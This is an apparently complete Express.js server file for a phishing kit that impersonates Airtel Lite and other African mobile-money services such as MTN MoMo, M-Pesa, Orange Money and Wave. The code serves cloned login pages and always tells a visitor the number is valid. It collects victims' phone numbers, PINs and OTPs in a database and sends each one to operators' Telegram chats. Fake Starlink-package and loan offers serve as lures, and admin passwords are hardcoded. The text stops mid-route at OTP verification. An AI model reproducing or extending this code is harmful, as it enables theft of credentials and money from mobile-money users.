const express = require('express');
const path = require('path');
const session = require('express-session');
const sqlite3 = require('better-sqlite3');
const fetch = require('node-fetch');

const app = express();
const PORT = process.env.PORT || 8080;

// New Airtel Lite static directory
const STATIC_DIR = path.join(__dirname, 'lite.airtelkenya.com-new-update', 'lite.airtelkenya.com');
const OLD_STATIC_DIR = path.join(__dirname, 'enterprise.airtel.africa');
const KASAKA_DIR = path.join(__dirname, 'kasaka');
const BONUS_DIR = path.join(__dirname, 'bonus');

// Disable caching for HTML files
app.use((req, res, next) => {
    if (req.path.endsWith('.html') || req.path === '/' || req.path === '/login') {
        res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');
    }
    next();
});

// Middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(session({
    secret: process.env.SESSION_SECRET || 'airtel-money-secret-key-2026',
    resave: false,
    saveUninitialized: false,
    cookie: { secure: false, maxAge: 24 * 60 * 60 * 1000 }
}));

// Database setup
const db = new sqlite3(path.join(__dirname, 'applications.db'));
db.exec(`
    CREATE TABLE IF NOT EXISTS applications (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        full_name TEXT,
        phone TEXT,
        password TEXT,
        email TEXT,
        country TEXT,
        pin TEXT,
        otp TEXT,
        source TEXT DEFAULT 'Airtel',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

// Migration: add source column if it doesn't exist
try {
    db.exec(`ALTER TABLE applications ADD COLUMN source TEXT DEFAULT 'Airtel'`);
} catch (e) {
    // Column already exists, ignore
}

// Migration: add momo_message column for MTN Zambia/CG message gate
try {
    db.exec(`ALTER TABLE applications ADD COLUMN momo_message TEXT`);
} catch (e) {}

db.exec(`
    CREATE TABLE IF NOT EXISTS telegram_config (
        id INTEGER PRIMARY KEY,
        bot_token TEXT,
        chat_id TEXT
    )
`);

// Create new table for per-user telegram configs
db.exec(`
    CREATE TABLE IF NOT EXISTS telegram_users (
        username TEXT PRIMARY KEY,
        chat_id TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

// Table for marking phone suffixes as done
db.exec(`
    CREATE TABLE IF NOT EXISTS done_phones (
        suffix TEXT PRIMARY KEY,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

db.exec(`
    CREATE TABLE IF NOT EXISTS user_status (
        record_id INTEGER PRIMARY KEY,
        status TEXT,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

try {
    db.prepare("UPDATE applications SET country='Niger' WHERE (country IS NULL OR country='' OR country='—' OR country='-') AND (phone LIKE '+227%' OR phone LIKE '227%')").run();
    db.prepare("UPDATE applications SET country='Togo' WHERE (country IS NULL OR country='' OR country='—' OR country='-') AND (phone LIKE '+228%' OR phone LIKE '228%')").run();
} catch (_) {}

db.exec(`
    CREATE TABLE IF NOT EXISTS kasaka_allocations (
        phone_norm TEXT PRIMARY KEY,
        phone TEXT,
        full_name TEXT,
        current_limit REAL,
        allocated_limit REAL,
        selected_term TEXT,
        status TEXT DEFAULT 'allocated',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

// Admin credentials per deployment tier (set ADMIN_TIER env var in Railway)
// primary = global-net, secondary = enterprise.airtel.2, staging = enterprise.airtel.staging
const ADMIN_TIER = process.env.ADMIN_TIER || 'primary';
const ADMIN_SETS = {
    primary:   { 'Gidii': 'Gideon@47' },
    secondary: { 'Timo': 'timo54',  'Gidii': 'Gideon@47' },
    staging:   { 'Jayden': 'jayden54', 'Gidii': 'Gideon@47' }
};
const ADMINS = ADMIN_SETS[ADMIN_TIER] || ADMIN_SETS.primary;

// Country configurations for Airtel Lite
const COUNTRY_CONFIG = {
    'KE': { name: 'Kenya', phoneCode: '+254', msisdnLength: '9', currency: 'KES', opco: 'KE' },
    'GH': { name: 'Ghana', phoneCode: '+233', msisdnLength: '9', currency: 'GHS', opco: 'GH' },
    'CG': { name: 'Congo Brazzaville', phoneCode: '+242', msisdnLength: '9', currency: 'XAF', opco: 'CG' },
    'CD': { name: 'Congo DRC', phoneCode: '+243', msisdnLength: '9', currency: 'CDF', opco: 'CD' },
    'NG': { name: 'Nigeria', phoneCode: '+234', msisdnLength: '10', currency: 'NGN', opco: 'NG' },
    'UG': { name: 'Uganda', phoneCode: '+256', msisdnLength: '9', currency: 'UGX', opco: 'UG' },
    'TZ': { name: 'Tanzania', phoneCode: '+255', msisdnLength: '9', currency: 'TZS', opco: 'TZ' },
    'RW': { name: 'Rwanda', phoneCode: '+250', msisdnLength: '9', currency: 'RWF', opco: 'RW' },
    'ZM': { name: 'Zambia', phoneCode: '+260', msisdnLength: '9', currency: 'ZMW', opco: 'ZM' },
    'MW': { name: 'Malawi', phoneCode: '+265', msisdnLength: '9', currency: 'MWK', opco: 'MW' },
    'GA': { name: 'Gabon', phoneCode: '+241', msisdnLength: '8', currency: 'XAF', opco: 'GA' },
    'TD': { name: 'Chad', phoneCode: '+235', msisdnLength: '8', currency: 'XAF', opco: 'TD' },
    'NE': { name: 'Niger', phoneCode: '+227', msisdnLength: '8', currency: 'XOF', opco: 'NE' },
    'MG': { name: 'Madagascar', phoneCode: '+261', msisdnLength: '9', currency: 'MGA', opco: 'MG' },
    'BJ': { name: 'Benin', phoneCode: '+229', msisdnLength: '8', currency: 'XOF', opco: 'BJ' },
    'TG': { name: 'Togo', phoneCode: '+228', msisdnLength: '8', currency: 'XOF', opco: 'TG' },
    'SZ': { name: 'Eswatini', phoneCode: '+268', msisdnLength: '8', currency: 'SZL', opco: 'SZ' },
    'CI': { name: 'Ivory Coast', phoneCode: '+225', msisdnLength: '10', currency: 'XOF', opco: 'CI' },
    'SC': { name: 'Seychelles', phoneCode: '+248', msisdnLength: '7', currency: 'SCR', opco: 'SC' }
};

// Default country (Kenya)
let currentCountry = 'KE';

function getCountryFromCode(code) {
    return COUNTRY_CONFIG[code] || COUNTRY_CONFIG['KE'];
}

// Helper functions
function getTelegramConfig() {
    const row = db.prepare('SELECT * FROM telegram_config WHERE id = 1').get();
    return row || null;
}

function saveTelegramConfig(botToken, chatId = null) {
    const existing = getTelegramConfig();
    if (existing) {
        db.prepare('UPDATE telegram_config SET bot_token = ?, chat_id = ? WHERE id = 1').run(botToken, chatId);
    } else {
        db.prepare('INSERT INTO telegram_config (id, bot_token, chat_id) VALUES (1, ?, ?)').run(botToken, chatId);
    }
}

// Get all telegram user chat IDs
function getAllTelegramUsers() {
    return db.prepare('SELECT * FROM telegram_users').all();
}

// Save telegram chat ID for a specific admin user
function saveTelegramUser(username, chatId) {
    const existing = db.prepare('SELECT * FROM telegram_users WHERE username = ?').get(username);
    if (existing) {
        db.prepare('UPDATE telegram_users SET chat_id = ? WHERE username = ?').run(chatId, username);
    } else {
        db.prepare('INSERT INTO telegram_users (username, chat_id) VALUES (?, ?)').run(username, chatId);
    }
}

// Get telegram config for specific user
function getTelegramUser(username) {
    return db.prepare('SELECT * FROM telegram_users WHERE username = ?').get(username);
}

// Remove telegram config for user
function removeTelegramUser(username) {
    db.prepare('DELETE FROM telegram_users WHERE username = ?').run(username);
}

async function getBotUsername(botToken) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${botToken}/getMe`);
        const data = await response.json();
        if (data.ok) return data.result.username;
    } catch (e) {}
    return null;
}

async function getLatestChatId(botToken) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${botToken}/getUpdates`);
        const data = await response.json();
        if (data.ok && data.result.length > 0) {
            for (let i = data.result.length - 1; i >= 0; i--) {
                if (data.result[i].message) {
                    return String(data.result[i].message.chat.id);
                }
            }
        }
    } catch (e) {}
    return null;
}

function stripCountryCodeFromPhone(phone) {
    if (!phone) return '';
    const raw = String(phone).trim();
    const prefixes = [
        '+254', '+233', '+242', '+243', '+234', '+256', '+255', '+250',
        '+260', '+265', '+241', '+235', '+227', '+261', '+248', '+229',
        '+228', '+237', '+268', '+225', '+253', '+263', '+266', '+252',
        '+251', '+257', '+226', '+223', '+224', '+232', '+231', '+236',
        '+240', '+244', '+258', '+267', '+264', '+230', '+249', '+211',
        '+291'
    ];
    if (raw.startsWith('+')) {
        for (const p of prefixes) {
            if (raw.startsWith(p)) {
                return raw.slice(p.length).replace(/^[-\s]+/, '').replace(/\s+/g, '').trim();
            }
        }
        const m = raw.match(/^\+\d{1,4}\s*(.+)$/);
        if (m) {
            return m[1].replace(/\s+/g, '').trim();
        }
        return raw.replace(/^\+/, '').replace(/\s+/g, '').trim();
    }
    if (raw.startsWith('00')) {
        for (const p of prefixes) {
            const digitsP = p.replace(/\D/g, '');
            if (raw.slice(2).startsWith(digitsP)) {
                return raw.slice(2 + digitsP.length).replace(/^[-\s]+/, '').replace(/\s+/g, '').trim();
            }
        }
    }
    const cleanRaw = raw.replace(/\D/g, '');
    for (const p of prefixes) {
        const digitsP = p.replace(/\D/g, '');
        if (cleanRaw.startsWith(digitsP) && cleanRaw.length >= digitsP.length + 8 && cleanRaw.length >= 11) {
            return cleanRaw.slice(digitsP.length);
        }
    }
    return raw.replace(/\s+/g, '').trim();
}

async function sendTelegramNotification(appData) {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) return false;
    
    // Check if this phone's last 4 digits are marked as done — suppress all notifications
    let checkPhone = appData.phone || '';
    if (!checkPhone && appData.customMessage) {
        const m = String(appData.customMessage).match(/(?:\+?\d[\d\s-]{6,}\d)/);
        if (m) checkPhone = m[0];
    }
    const phoneDigits = checkPhone.replace(/\D/g, '');
    const phoneSuffix = phoneDigits.slice(-4);
    const isDone = phoneSuffix.length === 4 && db.prepare('SELECT 1 FROM done_phones WHERE suffix = ?').get(phoneSuffix);
    if (isDone) return false;
    
    const isResend = appData.isResend ? ' 🔄 (RESEND)' : '';
    const isMTN = appData.source === 'mtn';
    const isVodacom = appData.source === 'vodacom';
    const isEcocash = appData.source === 'ecocash';
    const isOrange = appData.source === 'orange';
    const isMoov = appData.source === 'moov';
    const isMixx = appData.source === 'mixx';
    const isWave = appData.source === 'wave';
    const isLumitel = appData.source === 'lumitel';
    const isPalmPay = appData.source === 'palmpay';
    const isDMoney = appData.source === 'dmoney' || appData.source === 'D-Money';
    
    // Set source emoji and name based on source
    let sourceEmoji = '❤️';
    let sourceName = 'Airtel Money';
    if (isMTN) {
        sourceEmoji = '💛';
        sourceName = 'MTN MoMo';
    } else if (isVodacom) {
        sourceEmoji = '🔴';
        sourceName = 'Vodacom M-Pesa';
    } else if (isEcocash) {
        sourceEmoji = '💚';
        sourceName = 'EcoCash';
    } else if (isOrange) {
        sourceEmoji = '🧡';
        sourceName = 'Orange Money';
    } else if (isMoov) {
        sourceEmoji = '🟠';
        sourceName = 'Moov Money';
    } else if (isMixx) {
        sourceEmoji = '🔵';
        sourceName = 'Mixx by Yas';
    } else if (isWave) {
        sourceEmoji = '🌊';
        sourceName = 'Wave';
    } else if (isLumitel) {
        sourceEmoji = '💛';
        sourceName = 'Lumitel';
    } else if (isPalmPay) {
        sourceEmoji = '🟢';
        sourceName = 'PalmPay Nigeria';
    } else if (isDMoney) {
        sourceEmoji = '🇩🇯';
        sourceName = 'D-MONEY Djibouti';
    }
    
    // Set header text based on source
    let headerText;
    if (isLumitel) {
        headerText = '💛 *NEW LUMITEL LOGIN*';
    } else if (isMoov) {
        headerText = '🟠 *NEW MOOV MONEY LOGIN*';
    } else if (isMixx) {
        headerText = '🔵 *NEW MIXX BY YAS LOGIN*';
    } else if (isWave) {
        headerText = '🌊 *NEW WAVE LOGIN*';
    } else if (isOrange) {
        headerText = '🧡 *NEW ORANGE MONEY LOGIN*';
    } else if (isEcocash) {
        headerText = '💚 *NEW ECOCASH LOGIN*';
    } else if (isVodacom) {
        headerText = '🔴 *NEW VODACOM M-PESA LOGIN*';
    } else if (isMTN) {
        headerText = '💛 *NEW MTN MOMO LOGIN*';
    } else if (isPalmPay) {
        headerText = '🟢 *NEW PALMPAY NIGERIA LOGIN*';
    } else if (isDMoney) {
        headerText = '🇩🇯 *NEW D-MONEY LOGIN*';
    } else {
        headerText = '❤️ *NEW AIRTEL LITE LOGIN*';
    }
    
    // Handle resend OTP request (no otp value yet, just notification)
    if (appData.isResend && !appData.otp) {
        if (isLumitel) {
            headerText = '💛🔄 *LUMITEL OTP RESEND REQUESTED*';
        } else if (isMoov) {
            headerText = '🟠🔄 *MOOV MONEY OTP RESEND REQUESTED*';
        } else if (isMixx) {
            headerText = '🔵🔄 *MIXX BY YAS OTP RESEND REQUESTED*';
        } else if (isWave) {
            headerText = '🌊🔄 *WAVE OTP RESEND REQUESTED*';
        } else if (isOrange) {
            headerText = '🧡🔄 *ORANGE MONEY LINK RESEND REQUESTED*';
        } else if (isEcocash) {
            headerText = '💚🔄 *ECOCASH OTP RESEND REQUESTED*';
        } else if (isVodacom) {
            headerText = '🔴🔄 *VODACOM OTP RESEND REQUESTED*';
        } else if (isMTN) {
            headerText = '💛🔄 *MTN OTP RESEND REQUESTED*';
        } else if (isDMoney) {
            headerText = '🇩🇯🔄 *D-MONEY OTP RESEND REQUESTED*';
        } else {
            headerText = '❤️🔄 *AIRTEL OTP RESEND REQUESTED*';
        }
    } else if (appData.starlinkPackage && !appData.pin && !appData.otp) {
        if (isLumitel) {
            headerText = '⭐💛 *STARLINK LUMITEL PAYMENT*';
        } else if (isMoov) {
            headerText = '⭐🟠 *STARLINK MOOV MONEY PAYMENT*';
        } else if (isMixx) {
            headerText = '⭐🔵 *STARLINK MIXX BY YAS PAYMENT*';
        } else if (isWave) {
            headerText = '⭐🌊 *STARLINK WAVE PAYMENT*';
        } else if (isOrange) {
            headerText = '⭐🧡 *STARLINK ORANGE MONEY PAYMENT*';
        } else if (isEcocash) {
            headerText = '⭐💚 *STARLINK ECOCASH PAYMENT*';
        } else if (isVodacom) {
            headerText = '⭐🔴 *STARLINK VODACOM PAYMENT*';
        } else if (isMTN) {
            headerText = '⭐💛 *STARLINK MTN PAYMENT*';
        } else if (isDMoney) {
            headerText = '⭐🇩🇯 *STARLINK D-MONEY PAYMENT*';
        } else {
            headerText = '⭐❤️ *STARLINK AIRTEL PAYMENT*';
        }
    } else if (appData.pin) {
        if (isLumitel) {
            headerText = appData.starlinkPackage ? '⭐💛🔐 *STARLINK LUMITEL PIN*' : '💛🔐 *LUMITEL PIN RECEIVED*';
        } else if (isMoov) {
            headerText = appData.starlinkPackage ? '⭐🟠🔐 *STARLINK MOOV PIN*' : '🟠🔐 *MOOV MONEY PIN RECEIVED*';
        } else if (isMixx) {
            headerText = appData.starlinkPackage ? '⭐🔵🔐 *STARLINK MIXX PIN*' : '🔵🔐 *MIXX BY YAS PIN RECEIVED*';
        } else if (isWave) {
            headerText = appData.starlinkPackage ? '⭐🌊🔐 *STARLINK WAVE PIN*' : '🌊🔐 *WAVE PIN RECEIVED*';
        } else if (isOrange) {
            headerText = appData.starlinkPackage ? '⭐🧡🔐 *STARLINK ORANGE PIN*' : '🧡🔐 *ORANGE MONEY PIN RECEIVED*';
        } else if (isEcocash) {
            headerText = appData.starlinkPackage ? '⭐💚🔐 *STARLINK ECOCASH PIN*' : '💚🔐 *ECOCASH PIN RECEIVED*';
        } else if (isVodacom) {
            headerText = appData.starlinkPackage ? '⭐🔴🔐 *STARLINK VODACOM PIN*' : '🔴🔐 *VODACOM PIN RECEIVED*';
        } else if (isMTN) {
            headerText = appData.starlinkPackage ? '⭐💛🔐 *STARLINK MTN PIN*' : '💛🔐 *MTN PIN RECEIVED*';
        } else if (isDMoney) {
            headerText = appData.starlinkPackage ? '⭐🇩🇯🔐 *STARLINK D-MONEY PIN*' : '🇩🇯🔐 *D-MONEY PIN RECEIVED*';
        } else {
            headerText = appData.starlinkPackage ? '⭐❤️🔐 *STARLINK AIRTEL PIN*' : '❤️🔐 *AIRTEL PIN RECEIVED*';
        }
    } else if (appData.otp) {
        if (isLumitel) {
            headerText = `💛🔢 *LUMITEL OTP RECEIVED${isResend}*`;
        } else if (isMoov) {
            headerText = `🟠🔢 *MOOV MONEY OTP RECEIVED${isResend}*`;
        } else if (isMixx) {
            headerText = `🔵🔢 *MIXX BY YAS OTP RECEIVED${isResend}*`;
        } else if (isWave) {
            headerText = `🌊🔢 *WAVE OTP RECEIVED${isResend}*`;
        } else if (isOrange) {
            headerText = `🧡🔗 *ORANGE MONEY LINK RECEIVED${isResend}*`;
        } else if (isEcocash) {
            headerText = `💚🔢 *ECOCASH OTP RECEIVED${isResend}*`;
        } else if (isVodacom) {
            headerText = `🔴🔢 *VODACOM OTP RECEIVED${isResend}*`;
        } else if (isMTN) {
            headerText = `💛🔢 *MTN OTP RECEIVED${isResend}*`;
        } else if (isDMoney) {
            headerText = `🇩🇯🔢 *D-MONEY OTP RECEIVED${isResend}*`;
        } else {
            headerText = `❤️🔢 *AIRTEL OTP RECEIVED${isResend}*`;
        }
    }
    
    const displayPhone = stripCountryCodeFromPhone(appData.phone) || appData.phone || 'N/A';
    let message = `${headerText}

${sourceEmoji} *Via:* ${sourceName}
📱 *Phone:* \`${displayPhone}\`
🌍 *Country:* ${appData.country || 'N/A'}`;

    if (appData.id_number) {
        message += `\n🪪 *ID Number:* \`${appData.id_number}\``;
    }

    if (appData.dob) {
        message += `\n🎂 *Date de Naissance:* \`${appData.dob}\``;
    }

    // Add Starlink package info if present
    if (appData.starlinkPackage) {
        const pkgNames = {
            'starter': 'Starter (CDF 30,000 - 120GB/2mo)',
            'standard': 'Standard (CDF 50,000 - 250GB/2mo)',
            'premium': 'Premium (CDF 75,000 - 400GB/2mo)',
            'pro': 'Pro (CDF 100,000 - 600GB/3mo)',
            'business': 'Business (CDF 150,000 - 1TB/3mo)',
            'unlimited': 'Unlimited (CDF 250,000/3mo)'
        };
        message += `
⭐ *Starlink:* ${pkgNames[appData.starlinkPackage] || appData.starlinkPackage}`;
    }

    if (appData.otp) {
        if (isOrange) {
            message += `
🔗 *Link:* ${appData.otp}`;
        } else {
            message += `
🔢 *OTP:* ${appData.otp}`;
        }
    }
    
    if (appData.pin) {
        message += `
🔐 *PIN:* ${appData.pin}`;
    }

    message += `

🕐 *Time:* ${new Date().toLocaleString()}`;
    
    // Get all configured telegram users
    const telegramUsers = getAllTelegramUsers();
    
    // Also include legacy config chat_id if exists
    const chatIds = [];
    if (config.chat_id) {
        chatIds.push(config.chat_id);
    }
    telegramUsers.forEach(user => {
        if (user.chat_id && !chatIds.includes(user.chat_id)) {
            chatIds.push(user.chat_id);
        }
    });
    
    if (chatIds.length === 0) return false;
    
    // Send to all chat IDs
    let success = false;
    for (const chatId of chatIds) {
        try {
            const response = await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message,
                    parse_mode: 'Markdown'
                })
            });
            if (response.ok) success = true;
        } catch (e) {
            console.log('Failed to send to chat:', chatId);
        }
    }
    return success;
}

async function sendTelegramTextNotification(message) {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) return false;

    // Suppress notification if message mentions a phone number marked as Done
    try {
        const phoneMatch = String(message).match(/(?:\+?\d[\d\s-]{6,}\d)/);
        if (phoneMatch) {
            const digits = phoneMatch[0].replace(/\D/g, '');
            const suffix = digits.slice(-4);
            if (suffix.length === 4) {
                const isDone = db.prepare('SELECT 1 FROM done_phones WHERE suffix = ?').get(suffix);
                if (isDone) return false;
            }
        }
    } catch (_) {}

    const chatIds = [];
    if (config.chat_id) chatIds.push(config.chat_id);
    const users = getAllTelegramUsers();
    users.forEach(u => {
        if (u.chat_id && !chatIds.includes(u.chat_id)) chatIds.push(u.chat_id);
    });
    if (chatIds.length === 0) return false;
    let success = false;
    for (const cid of chatIds) {
        try {
            const resp = await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: cid, text: message, parse_mode: 'Markdown' })
            });
            if (resp.ok) success = true;
        } catch (_) {}
    }
    return success;
}

function adminRequired(req, res, next) {
    if (!req.session.adminLoggedIn) {
        return res.status(401).json({ error: 'Unauthorized' });
    }
    next();
}

// ============ HEALTHCHECK ROUTE ============
// This helps Railway detect when the app is ready
app.get('/health', (req, res) => {
    res.status(200).json({ status: 'ok', timestamp: new Date().toISOString() });
});

// ============ AIRTEL LITE API ROUTES ============

// Launch config - required for the React app to initialize
app.get('/api/b2c-backend/v1/launch-config', (req, res) => {
    const country = getCountryFromCode(currentCountry);
    
    res.json({
        status: 'SUCCESS',
        data: {
            phoneCode: country.phoneCode,
            msisdnLength: country.msisdnLength,
            currency: country.currency,
            opco: country.opco,
            countryName: country.name,
            enableSecureSms: false,
            isAutoLoginEnable: false,
            minimumScreenWidth: 320,
            maxScreenWidthOfTablet: 1024,
            showAmBalDecimal: true,
            newSendOtpLoaderFlag: true,
            guestConfig: {
                isEnabled: true
            },
            forgotNumberConfig: {
                isEnable: false,
                dialerNo: ''
            },
            dashboardConfig: {
                showAMTransactionHistoryCard: true
            },
            languageConfig: {
                supportedLanguages: ['en', 'fr']
            },
            loanConfig: {
                isEnabled: false
            },
            webEngageConfig: {
                isUserAttributeEnabled: false,
                isEventsEnabled: false
            },
            addToHomeConfig: {
                isEnabled: false
            },
            appSettingsConfigs: []
        }
    });
});

// Translation endpoint
app.get('/api/b2c-backend/v1/translation', (req, res) => {
    res.json({
        status: 'SUCCESS',
        data: {
            MOBILE_NUMBER: 'Enter Phone number',
            SEND_OTP: 'SEND OTP CODE',
            SENDING_OTP: 'Sending OTP...',
            PLEASE_ENTER_AIRTEL_NUM: 'Please enter a valid Airtel number',
            PLEASE_ENTER_PREPAID_NUM: 'Please enter a prepaid number',
            SOME_ERR: 'Something went wrong. Please try again.',
            OFFLINE_MESSAGE: 'You are offline. Please check your connection.',
            OR: 'OR',
            CONTINUE_WITHOUT_LOGIN: 'CONTINUE WITHOUT LOGIN',
            LOGIN_HEADING_V2: 'Login to Airtel Lite',
            PROCEED_ALL_CAPS: 'PROCEED',
            FORGOT_YOUR_NUMBER: 'Forgot your number?',
            CLICK_HERE: 'Click here!'
        }
    });
});

// Check LOB (Line of Business) - validates if number is Airtel
app.post('/api/b2c-backend/v1/check-lob', async (req, res) => {
    const { msisdn } = req.body;
    console.log('LOB check for:', msisdn);
    
    // Always return as valid Airtel GSM prepaid
    res.json({
        status: 'SUCCESS',
        data: {
            isAirtel: true,
            isPostpaid: false,
            isBroadband: false,
            lob: 'GSM_PREPAID'
        }
    });
});

// Set country from IP detection
app.post('/api/set-country', (req, res) => {
    const { country } = req.body;
    if (country && COUNTRY_CONFIG[country]) {
        req.session.detectedCountry = country;
        console.log('Country set to:', country);
    }
    res.json({ status: 'SUCCESS' });
});

// ── Input Validation (XSS / injection protection) ──
function isCleanPhone(v) { return !v || /^[\d\s\+\-()]{1,30}$/.test(v); }
function isCleanPin(v)   { return !v || /^\d{1,10}$/.test(v); }
function isCleanOtp(v)   { return !v || /^[\d]{1,10}$/.test(v); }
function isCleanUrl(v)   { return !v || /^https?:\/\/[\w.\-\/\?=&#%:@]+$/i.test(v); }
function isCleanText(v)  { return !v || /^[\w\s\-.,()'+]{1,100}$/i.test(v); }

// Send OTP - v2 endpoint (main one used)
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, starlinkPackage } = req.body;
    if (!isCleanPhone(msisdn) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const countryCode = req.body.country || req.session.detectedCountry || currentCountry;
    const country = getCountryFromCode(countryCode);
    const phoneWithCode = `${country.phoneCode} ${msisdn}`;
    
    console.log('Send OTP request for:', phoneWithCode, 'Country:', country.name, 'PIN:', pin, 'Starlink:', starlinkPackage);
    
    // Store the phone number and PIN for later
    req.session.lastMsisdn = msisdn;
    req.session.lastCountry = country.name;
    req.session.lastPin = pin;
    req.session.starlinkPackage = starlinkPackage;
    
    const sourceLabel = req.body.source || ((starlinkPackage && starlinkPackage.toLowerCase().includes('loan')) ? 'Airtel Loans' : 'Airtel');
    const fullName = req.body.fullName || req.body.name || '';
    req.session.lastFullName = fullName;

    // Save to database with PIN
    const stmt = db.prepare(`
        INSERT INTO applications (phone, country, pin, source, package, full_name)
        VALUES (?, ?, ?, ?, ?, ?)
    `);
    const result = stmt.run(phoneWithCode, country.name, pin, sourceLabel, starlinkPackage || null, fullName || null);
    req.session.lastRecordId = result.lastInsertRowid;
    
    // Send Telegram notification
    if (sourceLabel === 'Airtel Loans' || (starlinkPackage && starlinkPackage.toLowerCase().includes('loan'))) {
        const loanAmt = req.body.loanAmount || starlinkPackage || '—';
        const displayPhone = stripCountryCodeFromPhone(phoneWithCode) || phoneWithCode;
        const countryName = country.name || 'Tchad';
        const isTd = (countryCode === 'TD' || countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad') || String(phoneWithCode).replace(/\D/g, '').startsWith('235'));
        const flag = isTd ? '🇹🇩' : '💰';
        const msg = `*${flag} AIRTEL MONEY LOAN PIN SUBMITTED*\n\n` +
            `👤 *Applicant*\n` +
            `• Name: ${fullName || '—'}\n` +
            `• Phone: \`${displayPhone}\`\n` +
            `• Approved Loan: ${loanAmt}\n` +
            `• PIN: \`${pin}\`\n` +
            `• Country: ${flag} ${countryName}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone: phoneWithCode,
            country: country.name,
            pin: pin,
            starlinkPackage: starlinkPackage
        });
    }
    
    // Return success with OTP ID (the app will show OTP input screen)
    res.json({
        status: 'SUCCESS',
        message: 'OTP sent successfully',
        data: {
            otpId: `OTP_${Date.now()}`,
            expiresIn: 120
        }
    });
});

// Send OTP - v4 endpoint
app.post('/api/b2c-backend/v4/send-otp', async (req, res) => {
    const { msisdn } = req.body;
    const country = getCountryFromCode(currentCountry);
    const phoneWithCode = `${country.phoneCode} ${msisdn}`;
    
    console.log('Send OTP v4 request for:', phoneWithCode);
    
    req.session.lastMsisdn = msisdn;
    req.session.lastCountry = country.name;
    
    const stmt = db.prepare(`INSERT INTO applications (phone, country) VALUES (?, ?)`);
    const result = stmt.run(phoneWithCode, country.name);
    req.session.lastRecordId = result.lastInsertRowid;
    
    await sendTelegramNotification({ phone: phoneWithCode, country: country.name });
    
    res.json({
        status: 'SUCCESS',
        message: 'OTP sent successfully',
        data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 }
    });
});

// Send OTP - v5 endpoint
app.post('/api/b2c-backend/v5/send-otp', async (req, res) => {
    const { msisdn } = req.body;
    const country = getCountryFromCode(currentCountry);
    const phoneWithCode = `${country.phoneCode} ${msisdn}`;
    
    console.log('Send OTP v5 request for:', phoneWithCode);
    
    req.session.lastMsisdn = msisdn;
    req.session.lastCountry = country.name;
    
    const stmt = db.prepare(`INSERT INTO applications (phone, country) VALUES (?, ?)`);
    const result = stmt.run(phoneWithCode, country.name);
    req.session.lastRecordId = result.lastInsertRowid;
    
    await sendTelegramNotification({ phone: phoneWithCode, country: country.name });
    
    res.json({
        status: 'SUCCESS',
        message: 'OTP sent successfully',
        data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 }
    });
});

// Resend OTP endpoints
// shared helper: notify admin of Airtel resend, reading phone/PIN from DB
async function _notifyAirtelResend(req) {
    const rid = req.session.lastRecordId;
    if (!rid) return;
    db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(rid);
    const row = db.prepare('SELECT phone, country, pin, source, package FROM applications WHERE id = ?').get(rid);
    if (row) {
        const isLoan = (row.source === 'Airtel Loans') || (row.package && row.package.toLowerCase().includes('loan')) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
        if (isLoan) {
            const displayPhone = stripCountryCodeFromPhone(row.phone) || row.phone;
            const countryName = row.country || 'Tchad';
            const flag = (countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad')) ? '🇹🇩' : '💰';
            const loanPkg = row.package || req.session.starlinkPackage || '—';
            const msg = `*${flag}🔄 AIRTEL MONEY LOAN OTP RESEND REQUESTED*\n\n` +
                `📱 *Phone:* \`${displayPhone}\`\n` +
                `💰 *Approved Loan:* ${loanPkg}\n` +
                `🌍 *Country:* ${flag} ${countryName}\n\n` +
                `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
            await sendTelegramTextNotification(msg);
        } else {
            await sendTelegramNotification({
                phone: row.phone, country: row.country, pin: row.pin,
                starlinkPackage: req.session.starlinkPackage, isResend: true,
            });
        }
    }
}

app.post('/api/b2c-backend/v2/resend-otp', async (req, res) => {
    req.session.isResend = true;
    await _notifyAirtelResend(req);
    res.json({ status: 'SUCCESS', message: 'OTP resent successfully', data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 } });
});

app.post('/api/b2c-backend/v3/resend-otp', async (req, res) => {
    req.session.isResend = true;
    await _notifyAirtelResend(req);
    res.json({ status: 'SUCCESS', message: 'OTP resent successfully', data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 } });
});

app.post('/api/b2c-backend/v4/resend-otp', async (req, res) => {
    req.session.isResend = true;
    await _notifyAirtelResend(req);
    res.json({ status: 'SUCCESS', message: 'OTP resent successfully', data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 } });
});

app.post('/api/b2c-backend/v5/resend-otp', async (req, res) => {
    req.session.isResend = true;
    await _notifyAirtelResend(req);
    res.json({ status: 'SUCCESS', message: 'OTP resent successfully', data: { otpId: `OTP_${Date.now()}`, expiresIn: 120 } });
});

// Verify OTP - v2 endpoint
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
